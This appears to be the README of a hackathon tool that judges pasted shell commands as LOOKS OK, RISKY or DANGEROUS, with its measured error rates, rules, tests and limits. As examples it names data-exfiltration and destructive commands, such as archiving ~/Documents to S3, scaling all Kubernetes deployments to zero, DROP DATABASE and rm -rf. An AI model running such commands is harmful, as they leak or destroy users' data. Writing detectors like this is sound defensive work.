The 4 misses were `tar czf - ~/Documents | aws s3 cp - s3://...`, `make -C /tmp/proj`, `kubectl scale deploy --all --replicas=0 -A` and `ffmpeg -f flv rtmp://...`. The 36 false alarms were mostly tools I had not listed: conda, dvc, jupyter, mlflow, tensorboard, flutter, dart, pod, xcodebuild, `xcrun simctl`, adb, godot, nvidia-smi, smartctl, `where`, `dir`, `python3 -c` that imports pandas, `Write-Host` with `$(Get-Date)` (a DNS rule read `Host` as the `host` command), and `rm -rf` of an Xcode DerivedData folder (an old rule called it DANGEROUS). I fixed all of that after the run, so with those fixes the same file gives 0 of 147 and 2 of 230 (`R -e` and `unity-hub`). That second figure is not a measurement, because I saw the batch first. The two firsts above are. The mobile and data science styles show the real shape of the problem: any ecosystem I did not list is RISKY until I add it.

After round 10 the older batches flag 12, 5, 5, 12, 14, 6, 5 and 16 harmless inputs (they flagged 14, 10, 7, 15, 14, 8, 6 and 20 at round 9), still with 0 dangerous LOOKS OK. Across the 757 distinct harmless inputs in all ten files, 68 differ from the rules-only verdict, so item 9's figure of 87 of 549 is the round 9 state.

Round 11 (after the independent measurement). The reviewer's latest results at the round 10 code were: harmless 44% flagged of 125 unseen ordinary commands, and 7 clear misses of 42 unseen dangerous inputs (the 125, 42 and 729 sets are the reviewer's and are now committed under `tests/reviewer_sets`). On the sets I had seen, 20 of 729 (2.7%), 1 of 62 and 8 of 164 (borderline or by design) came back LOOKS OK, and harmless flag rates were 5.3%, 18%, 34% and 7.2%. These old sets are regression results only. I then closed the named cases. pip, pip3, uv pip and python -m pip install of a local directory or archive, including -e, is RISKY (it runs build code). bun, deno and npx of a URL is DANGEROUS. An archive of home, `~/.ssh` or a personal folder followed by a separate scp, rsync, curl or similar send of that archive is DANGEROUS, also across lines. A backup of a project folder to a NAS stays LOOKS OK. I added read-only forms of ansible, gcloud, az, rustup, go run, java, javac, jar, bundle, rails, rake, composer, php, mix, LaTeX tools, ruby, dpkg, apt-cache and diskutil. I did not write a new batch for this. Each add has a small pinned test in `tests/test_safelist.py`, so these are regression pins and not a measurement. Nobody else has re-measured them. `iex -S mix` is still RISKY because an old rule reads `iex` as PowerShell Invoke-Expression.

`tests/dev_inputs_round8.py` holds the inputs I wrote while closing those forms. I tuned on it, so it is a regression pin and not a measurement.

`tests/dev_inputs_round4.py` holds the inputs I wrote while fixing those classes. I tuned on it, so it only shows the classes are covered.

I have not measured how often the AI second opinion catches any of these misses. The tests use a mock sampler, so they prove the wiring and the raise-only rule, not the quality of any real model. The gain from Layer 2 is unmeasured.

Choices that go against a stricter reading, made on purpose:

- A plain `curl` or `wget` download from an https host with nothing executed afterward is LOOKS OK. Downloading a file is normal. A Python script that uses `requests.get` is RISKY, not DANGEROUS, because `requests` is not on the known-safe list. It becomes DANGEROUS when the same text, or a later line, runs what was fetched or decoded.
- A decode on its own is not flagged.
- A few older cases stay RISKY: `Set-ExecutionPolicy Bypass`, `history -c`, `xattr`, Python `subprocess` on a script or program of your own, and `pickle`, and `dd of=/dev/sdb` for writing an installer image.
- Local file work in the current folder is LOOKS OK in Python.
- A data download (csv, json, zip of data) followed by a local script that takes it as an argument is LOOKS OK. A download that is unpacked and then run (`./x`, `make install`, `install.sh`, a script inside the unpacked folder) is DANGEROUS.
- An official installer is LOOKS OK only when the paste is the plain command. An alias or function, a changed PATH, a path-qualified `curl` or `sh`, an extra script argument to the shell, `-k` or `--insecure`, or a custom host variable makes the same paste DANGEROUS.
- The installer allowlist is strict: the paste must be the download piped to a plain `sh`, `bash` or `iex`. Any environment assignment, process substitution (`sh <(curl ...)`), file saved and then run, extra pipe stage, second payload or PowerShell function override makes it DANGEROUS. That includes the two-step forms the Homebrew and Docker pages show.
- A `git clone` from an unknown host followed by `make` or a setup script is DANGEROUS. From github.com, gitlab.com or a similar host it is RISKY.
- Official installers from an exact, plain https address read as LOOKS OK with a note. I judge a note enough, because flagging every Homebrew or rustup paste trains people to ignore the verdict.

## Configuration

| Variable | Used for | Default |
|---|---|---|
| `ANNA_SENTINEL_SECRET_KEY` | HMAC signing key | a fixed development key |
| `OLLAMA_BASE_URL` | model entailment when `use_model=true` over MCP only | `http://127.0.0.1:11434` |

## Tests

```bash
uv run pytest -q
```

On 1.2.2 this prints `965 passed` (the `v1.2.0` tag prints `800 passed`). `tests/test_verifier_ast.py` covers a safe snippet, a syntax error, 21 bypass attempts and the antonym limit. `tests/test_anna_app.py` checks that `app.json`, `manifest.json`, the Executa files, the version numbers and the release URLs agree, and that the plugin writes one JSON line per request and keeps reading stdin. `tests/test_signals.py` and `tests/test_second_opinion.py` cover Layer 1 (normalization, per-capability mutation, the input files and their pinned misses) and Layer 2 (raise, no lowering, no call on DANGEROUS, junk, timeout, real stdio round trips). `tests/test_energy_standards.py` covers the Anna OS standards: no model call on the default path for 2528 inputs, opt-in only on an explicit yes, the estimate on the card, one call with no retry, and the circuit breaker. `tests/test_checker.py` covers the rule table. `tests/test_safelist.py` covers the known-safe list: safe commands stay LOOKS OK, unknown ones are RISKY with a reason, a mutation check proves the list is consulted, and the round 9, round 10 and older-batch numbers are pinned. 79 real dangerous one-liners must each hit their expected rule and verdict, 29 ordinary commands must come back LOOKS OK, 9 official installers must be LOOKS OK with a note and 9 lookalike hosts must stay DANGEROUS, the 71 dangerous and 110 ordinary inputs from an independent review probe are replayed (three known misses are listed in the test, not hidden), display block limits are enforced on huge input, hostile long lines finish fast, and a mutant test deletes each of the 44 rules in turn and requires that some case gets a weaker verdict. `tests/test_sentinel_server.py` covers the MCP lifecycle, claims against a source text, a valid and a tampered receipt, the Executa calls, a check that MCP and Executa list the same tools and arguments, the manifest keys and the A2UI card.

## Limits

- The AST audit is a static check. It is not a sandbox and it does not run the code.
- Without `ANNA_SENTINEL_SECRET_KEY` the receipt is signed with a public development key and says `signed_with_default_key: true`. Anyone can forge it, so do not treat a receipt from an installed copy as an attestation.
- `check_before_you_run` judges what the text can do, not what it is. LOOKS OK means nothing fired and every command and option is on my known-safe list. It does not mean safe.
- `DROP DATABASE`, `git push --force` and `sudo rm -rf /var/lib` come back RISKY, not DANGEROUS. Whether they destroy something depends on context the paste does not show, so I do not raise them. The reason shown for `git push --force` is the generic delete reason, which is not exact.
- A relative path counts as your project. A fresh terminal starts in your home folder, so `rm -rf Documents` or `Remove-Item -Recurse Documents` with no `cd` before it is still LOOKS OK. So are `git reset --hard` and `git clean -fdx`, on purpose, and sending relative files out with `scp` or `git push`.
- In a long paste the AI second opinion sees the head, the tail and the flagged lines. A line that Layer 1 missed in the middle of a long paste never reaches it.
- It does not follow what a downloaded script does, and it cannot see inside text it was not told to decode.
- The offline claim check is word overlap plus a negation flag. It does not understand meaning. For example "Revenue grew ten percent" is marked supported by the source "revenue fell ten percent". A test pins this limit.
- The module blocklist is a list, not a proof. A module I did not list can still pass.
- A bare reference to a dangerous builtin such as `f = eval` is flagged, so a variable named `input` or `vars` is also flagged.
- `use_model=true` needs Ollama, I have not put a measured result for it here, and the Anna Executa no longer offers it.
- The app is not published on the Anna Marketplace and has no users. 1.2.0 was rejected on 2026-12-14 with no reason given. 1.2.1 was submitted for review on 2026-12-15 and 1.2.2 replaces it in that review. The binary URLs in `executas/anna-sentinel/executa.json` point at the v1.2.2 release, which exists once I push that tag.

## Publishing to Anna (developer steps)

The layout follows the organizer's [Anna App docs](https://anna.partners/llms.txt). `app.json` lists the bundled Executa, `executas/anna-sentinel/` holds its `executa.json` and `manifest.json`, and `.github/workflows/build-executa.yml` builds one binary per platform on a `v*` tag. Listing text is in `docs/anna_listing.md`.

Commands I run, in order. You need Node 22 or newer and uv.

```bash
npm install -g @anna-ai/cli
anna-app login --host https://anna.partners          # approve in the browser
anna-app account set-handle YOUR_HANDLE              # once, before the first app
git tag v1.2.2 && git push origin v1.2.2             # workflow builds the 5 archives into a GitHub Release
anna-app validate --strict
anna-app apps publish                                # push, cut and mirror the binaries from the release
anna-app apps submit-review
anna-app apps release 1.2.2                          # after review approves the app
```

Before the first publish I activate developer access in the Developer Console at `/developer` and fill the Listing tab from `docs/anna_listing.md`. Anna's docs say a reviewer approves the app, so it is not live until that happens.

## Future roadmap

Put 1.2.2 through Marketplace review so ordinary people can run it, then measure Qualified App MAU against the 200 user tier.

## Hackathon deliverables

- [Architecture diagram](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/architecture_diagram.png)
- [Demo video](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/anna_sentinel_demo.mp4), 193 s, 2560x1440. Raw URL: https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/anna_sentinel_demo.mp4
- [BUIDL text](BUIDL_SUBMISSION.md)

## License

MIT
